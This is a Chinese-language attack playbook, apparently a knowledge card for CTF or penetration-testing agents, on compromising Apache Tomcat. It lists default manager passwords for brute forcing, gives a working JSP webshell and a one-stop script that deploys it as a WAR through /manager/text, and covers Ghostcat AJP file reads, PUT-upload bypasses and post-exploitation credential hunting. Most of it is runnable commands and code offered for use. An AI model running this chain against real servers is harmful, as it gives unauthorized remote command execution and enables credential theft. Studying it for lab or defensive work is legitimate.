---
title: Tomcat Manager 弱口令与 WAR 部署利用
categories: ["web"]
topics: ["manager 弱口令", "WAR 部署 getshell", "manager-script 权限", "AJP Ghostcat"]
signals: ["/manager/html", "tomcat-users.xml", "AJP13", "WAR", "manager-script"]
load_when: 目标是 Tomcat（含外置部署的 Spring Boot 应用），命中 /manager/html 或 8009 端口时加载，用于从弱口令到 WAR 部署再到 AJP 文件读取。
---

# Tomcat Manager 弱口令与 WAR 部署利用

> **适用版本**：Tomcat 7 / 8 / 8.5 / 9 / 10.1（10.1 起 manager 默认仅允许本地或需显式放行）；manager 是否安装、是否允许远程，一律以实测为准。
> **最后更新**：2026-12-05
> **覆盖**：manager 角色与认证、弱口令爆破、`/manager/text` 部署 WAR、JSP 马与打包、AJP Ghostcat 读文件、`context.xml` 注入、日志与临时目录。
> **参考**：Tomcat 官方 Manager How-To、Security-How-To、AJP Connector 文档；Ghostcat 相关问题以 Apache 安全公告核对版本。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/manager/html` 返回 401 且响应头 `WWW-Authenticate: Basic realm="Tomcat Manager Application"`；`/manager/status`、`/host-manager/html`、`/docs/`、`/examples/` 任一可访问（完整发行版特征）；响应头 `Server: Apache-Coyote/1.1` 或 `Server: Apache Tomcat/9.x`；8009 端口被识别为 `ajp13`。

5 分钟命令清单：

```bash
T=http://target:8080
# 1) manager / host-manager / 文档 是否存在
for p in /manager/html /manager/text /manager/status /host-manager/html /docs/ /examples/; do
  printf '%-24s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "$T$p")"
done
# 2) 版本指纹
curl -s -i "$T/manager/html" | sed -n '1,12p'
curl -s "$T/docs/config/" | grep -oiE 'tomcat/[0-9.]+' | head -3
# 3) AJP 与备份文件
nc -zv -w3 target 8009 2>&1
for f in /WEB-INF/web.xml /META-INF/context.xml /conf/tomcat-users.xml.bak; do
  printf '%-32s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' "$T$f")"
done
```

| 现象 | 推断 |
| --- | --- |
| `/manager/html` 401 + `realm="Tomcat Manager Application"` | manager 存在，走弱口令路线 |
| 403 且 body 含 `RemoteAddrValve` | 只允许 127.0.0.1，需 SSRF 或 Host 头绕过 |
| `/manager/text` 401 而 `/manager/html` 404 | 只部署了 text 接口，全程用 curl 直接 `deploy` |
| 8009 开放 | AJP 在跑，试 Ghostcat 读 `WEB-INF/web.xml` |
| 口令正确但仍 403 | 账号缺 `manager-gui`，但可能有 `manager-script`，改用 text 接口 |
| 首页是 Spring Boot Whitelabel | 内嵌 Tomcat 默认无 manager，转 actuator 卡 |

## 核心知识点

### 1. manager 应用与角色模型

权限完全由角色决定，`conf/tomcat-users.xml` 中每个账号绑定一个或多个角色：

| 角色 | 能力 | 利用价值 |
| --- | --- | --- |
| `manager-gui` | HTML 界面 | 图形化 deploy/undeploy，便于人工操作 |
| `manager-script` | `/manager/text/*` | **最高**：curl 直接部署 WAR |
| `manager-jmx` | `/manager/jmxproxy/*` | 读写 MBean，可改连接池、触发 reload |
| `manager-status` | `/manager/status` | 读 JVM、线程、连接器状态做信息收集 |
| `admin-gui` / `admin-script` | host-manager | 管理虚拟主机，可新增 Context |

拿到任一口令后先用 `/manager/text/list` 确认权限，比反复试 HTML 页快得多。

### 2. 弱口令与认证方式

默认账号已被移除，但镜像与教学环境常保留以下组合：

| 用户名 | 密码 | 说明 |
| --- | --- | --- |
| `tomcat` | `s3cret` | 官方文档示例值，被大量复制 |
| `tomcat` | `tomcat` | 历史默认 |
| `admin` | `admin` / `admin123` / `123456` | 自建环境常见 |
| `manager` | `manager` / `tomcat` | 自定义用户名 |
| `role1` / `both` | `tomcat` | 老版本示例账号 |

```bash
for p in tomcat:s3cret tomcat:tomcat admin:admin admin:admin123; do
  printf '%s  %s\n' "$(curl -s -o /dev/null -w '%{http_code}' -u "$p" "$T/manager/text/list")" "$p"
done
curl -s --digest -u tomcat:s3cret "$T/manager/text/list"   # DIGEST 认证时加 --digest
```

BASIC 还是 DIGEST 看 401 响应头：Digest 会带 `nonce`，此时用 `curl --digest` 自动完成握手；口令含 `:` 会被错误拆分，注意变形。

### 3. `/manager/text` 部署 WAR getshell

```bash
cd /tmp && zip -q -r shell.war index.jsp    # index.jsp 见下方最小 JSP 马
curl -s -u 'tomcat:s3cret' "$T/manager/text/deploy?path=/shell&update=true" --upload-file shell.war
curl -s -u 'tomcat:s3cret' "$T/manager/text/list"          # 确认 context 已上线
curl -s "$T/shell/index.jsp?cmd=id"                        # 访问触发 JSP 编译
curl -s -u 'tomcat:s3cret' "$T/manager/text/undeploy?path=/shell"   # 清理
```

- `deploy` 支持 `war=file:/绝对路径/x.war`（服务器本地已有文件时无需上传）与直接上传两种形态。
- `path` 必须以 `/` 开头；`path=/` 覆盖 ROOT，慎用。
- 成功返回 `OK - Deployed application at context path [/shell]`；`FAIL - ...` 会带原因，按原因修。
- 部署落在 `webapps/shell/`，编译产物在 `work/Catalina/localhost/shell/`。

最小 JSP 马（兼容 JDK 8+，无需第三方库）：

```jsp
<%@ page contentType="text/plain" %><%@ page import="java.io.*" %>
<% String c=request.getParameter("cmd");
   if(c!=null){Process p=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
   BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));
   String l; while((l=r.readLine())!=null) out.println(l);} %>
```

注意：WAR 根目录直接是 `index.jsp`（不要多一层文件夹）；Tomcat 10.x 是 Jakarta EE 包名，纯 JSP 脚本仍可用，引用 `javax.*` 的自定义类需改成 `jakarta.*`（需实测）；Linux 文件名大小写敏感，访问路径与 WAR 内文件必须完全一致。

### 4. AJP Ghostcat：读 WEB-INF 与绕过本地绑定

受影响版本的 AJP 连接器（默认 8009）允许通过 `req_attribute` 注入 `javax.servlet.include.path_info` 与 `javax.servlet.include.servlet_path`，从而读取 webapps 下任意文件：

```bash
nmap -p8009 -sV target
python3 ajpShooter.py http://target:8080 8009 /WEB-INF/web.xml read
python3 ajpShooter.py http://target:8080 8009 /META-INF/context.xml read
```

- 先读 `/WEB-INF/web.xml` 拿 servlet 映射与 filter，再读 `/WEB-INF/classes/*.properties` 找数据库口令。
- 只能读 webapps 目录内文件，别试图读 `/etc/passwd`；读取 404 多为版本已修复。
- 若 HTTP Connector 只绑 `127.0.0.1`，AJP 常仍对外，可通过 AJP 直接请求已部署的 JSP，绕过 HTTP 侧绑定。

### 5. `context.xml` 注入、日志与临时目录

能部署 WAR 就等于能控制 `META-INF/context.xml`，它会被当作上下文配置解析：

```xml
<Context>
  <Resources className="org.apache.catalina.webresources.StandardRoot">
    <PreResources className="org.apache.catalina.webresources.DirResourceSet" base="/tmp" webAppMount="/" />
  </Resources>
  <Manager pathname="" />
</Context>
```

其它可读信息源：`work/Catalina/localhost/<app>/org/apache/jsp/*.java`（JSP 编译后的 Java 源码，泄露业务逻辑与硬编码凭据）；`logs/catalina.out`、`logs/localhost_access_log.*.txt`（路径、参数、token 明文）；`temp/`、`work/`（上传临时文件与编译产物，常是写 JSP 的落点）；`/manager/status` 的 JVM 段含 `-D` 启动参数（数据库口令、密钥路径）。

## 攻击链与解题流程

### Step 1 确认 Tomcat 与 manager 是否存在

- **目的**：区分「完整发行版 + manager」与「精简部署 / 内嵌 Tomcat」，避免在无 manager 的目标上耗时间。
- **命令**：遍历 `/`、`/manager/html`、`/manager/text`、`/manager/status`、`/host-manager/html`、`/docs/`，记录状态码与体积。
- **前提**：HTTP 端口可达。
- **失败分支**：全 404 但首页像 Tomcat → 换端口（8080/8081/8090/8443）、试尾斜杠、试大小写；确认内嵌则转 actuator 卡。

### Step 2 弱口令与角色探测

- **目的**：拿到具备 `manager-script` 或 `manager-gui` 的账号。
- **命令**：`curl -s -u 'tomcat:s3cret' "$T/manager/text/list" | head -20`。
- **前提**：`/manager/text` 返回 401（存在）而非 404。
- **失败分支**：全 401 → 换字典与用户名变形；403 含 `RemoteAddrValve` → 需 SSRF 从本机打；404 → manager 未部署，转 Step 5。

### Step 3 部署 WAR getshell

- **目的**：在 webapps 下获得可控 JSP 并执行命令。
- **命令**：

```bash
zip -q -r /tmp/shell.war index.jsp
curl -s -u "$U:$P" "$T/manager/text/deploy?path=/x&update=true" --upload-file /tmp/shell.war
curl -s "$T/x/index.jsp?cmd=id"
```

- **前提**：账号具备 `manager-script`，且 deploy 未被 `deployIgnore`/`deployXML` 策略禁用。
- **失败分支**：`FAIL - Context already exists` → 加 `update=true` 或换 path；`Invalid WAR file` → 检查 zip 层级；deploy 403 → 只有 `manager-gui`，改用 HTML 表单上传。

### Step 4 后利用：读配置、找凭据、横向

- **目的**：从「能执行命令」推进到 flag 或内网资产。
- **命令**：`cmd=cat /opt/tomcat/conf/tomcat-users.xml`、`cmd=find / -name '*.properties' -maxdepth 4 2>/dev/null | head`、`cmd=env`。
- **前提**：JSP 可执行且进程有读权限。
- **失败分支**：无回显 → `cmd=id>/tmp/o;cat /tmp/o` 或反弹 shell；`Runtime.exec` 单参数失败 → 用 `/bin/sh -c` 数组形式。

### Step 5 AJP 兜底：无 manager 时读配置

- **目的**：manager 不可用时用 AJP 拿配置与凭据。
- **命令**：`nmap -p8009 -sV target`、`python3 ajpShooter.py http://target:8080 8009 /WEB-INF/web.xml read`。
- **前提**：8009 开放且版本落在受影响区间（需实测，按公告核对）。
- **失败分支**：连接被拒 → AJP 已关闭或仅监听本地；读取 404 → 版本已修复，改走日志包含或应用上传接口。

## 常见变体与绕过

- **只允许本地**：`RemoteAddrValve` 限 `127.0.0.1`，用 SSRF（图片拉取、URL 导入、健康检查）从本机命中 manager；也可试 `Host: localhost`、`Host: 127.0.0.1`。
- **只有 text 接口**：`/manager/html` 404 但 `/manager/text` 存在，全程 curl，别被 HTML 页误导。
- **PUT 任意文件写**：`DefaultServlet` 的 `readonly=false` 时可 PUT 写 JSP，路径加 `%20`、`/`、`::$DATA`（Windows）绕过后缀检查。
- **应用上传接口**：上传落到 `webapps/` 且不过滤 `.jsp`，等价于 WAR 部署。
- **体积受限**：改用 `deploy?war=file:/tmp/x.war`，先用上传或日志写入把 war 落到本地磁盘。
- **容器化目标**：`webapps` 可能是临时挂载卷，部署后重启丢失，优先写到持久目录（需实测）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/依赖 | 用途 |
| --- | --- | --- |
| curl | 7.6x+ | BASIC/DIGEST 认证、text 接口部署与上传 |
| zip / jar | 任意 | 打包 WAR |
| nc / nmap | 最新 | 8009 存活与版本识别 |
| ajpShooter / ajpy | Python 3 | AJP Ghostcat 文件读取 |
| metasploit | 6.x（`tomcat_mgr_deploy`） | 自动化部署与 payload 生成 |

### 模板 1：弱口令 + 部署一站式

```bash
T=${1:-http://target:8080}; U=${2:-tomcat}; P=${3:-s3cret}
code=$(curl -s -o /dev/null -w '%{http_code}' -u "$U:$P" "$T/manager/text/list")
[ "$code" != "200" ] && { echo "auth fail: $code"; exit 1; }
mkdir -p /tmp/w && cd /tmp/w || exit 1
cat > index.jsp <<'EOF'
<%@ page contentType="text/plain" %><%@ page import="java.io.*" %>
<% String c=request.getParameter("cmd");
   if(c!=null){Process p=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
   BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));
   String l; while((l=r.readLine())!=null) out.println(l);} %>
EOF
zip -q -r /tmp/shell.war index.jsp
curl -s -u "$U:$P" "$T/manager/text/deploy?path=/x&update=true" --upload-file /tmp/shell.war
curl -s "$T/x/index.jsp?cmd=id"
```

### 模板 2：AJP 批量读配置

```bash
T=http://target:8080; P=8009
for f in /WEB-INF/web.xml /WEB-INF/classes/application.properties /META-INF/context.xml; do
  echo "===== $f"; python3 ajpShooter.py "$T" "$P" "$f" read 2>/dev/null | head -60
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 401 就当口令错误 | 账号存在但缺角色 | 分别试 `/manager/text/list` 与 `/manager/html`，403 与 401 含义不同 |
| DIGEST 认证用 BASIC 试 | 一直 401 且响应含 `nonce` | 加 `curl --digest`，看 `WWW-Authenticate` 是否为 `Digest` |
| WAR 打包层级错 | `FAIL - Invalid WAR file` 或 404 | `unzip -l` 确认根目录直接是 JSP |
| 部署成功但访问 404 | 上下文名与 path 不一致 | `list` 看实际 context path 再请求 |
| JSP 空白页 | 编译失败但错误页被关 | 查 `logs/localhost.*`；先部署 `out.print(1+1)` 验证链路 |
| AJP 读到 404 | 路径不在 webapps 内或已修复 | 先用 `/WEB-INF/web.xml` 验证链路 |
| 部署后未清理 | 第二次部署冲突 | 每次先 `undeploy?path=/x` 再 deploy |

## 进阶方向

- `manager-jmx` 的 `/manager/jmxproxy` 可改 `DataSource.url`，把连接指向自建 MySQL 触发 JDBC 侧利用（需驱动支持）。
- host-manager 新增虚拟主机后，用 `docBase` 指向含 JSP 的目录，绕过 `deployIgnore` 限制。
- 开启 `RewriteValve`/SSI 时可在静态资源里执行命令，绕过 JSP 上传需求。
- 会话持久化：`Manager` 的 `pathname` 指向可写目录时，会话文件可被替换为本地反序列化 gadget（需 classpath 有可用链）。

## 参考来源

1. Tomcat Manager How-To — https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html（访问于 2026-12-05）
2. Tomcat 安全配置 Security-How-To — https://tomcat.apache.org/tomcat-9.0-doc/security-howto.html（访问于 2026-12-05）
3. AJP Connector 配置文档 — https://tomcat.apache.org/tomcat-9.0-doc/config/ajp.html（访问于 2026-12-05）
4. Tomcat 10.1 Manager 文档（远程访问收紧） — https://tomcat.apache.org/tomcat-10.1-doc/manager-howto.html（访问于 2026-12-05）
5. Apache Tomcat 安全公告列表 — https://tomcat.apache.org/security.html（访问于 2026-12-05）
6. NVD 漏洞检索 — https://nvd.nist.gov/vuln/search（访问于 2026-12-05）
7. PayloadsAllTheThings（Tomcat 段） — https://github.com/swisskyrepo/PayloadsAllTheThings（访问于 2026-12-05）
8. ajpShooter 工具仓库 — https://github.com/00theway/Ghostcat-CNVD-2020-10487（访问于 2026-12-05）
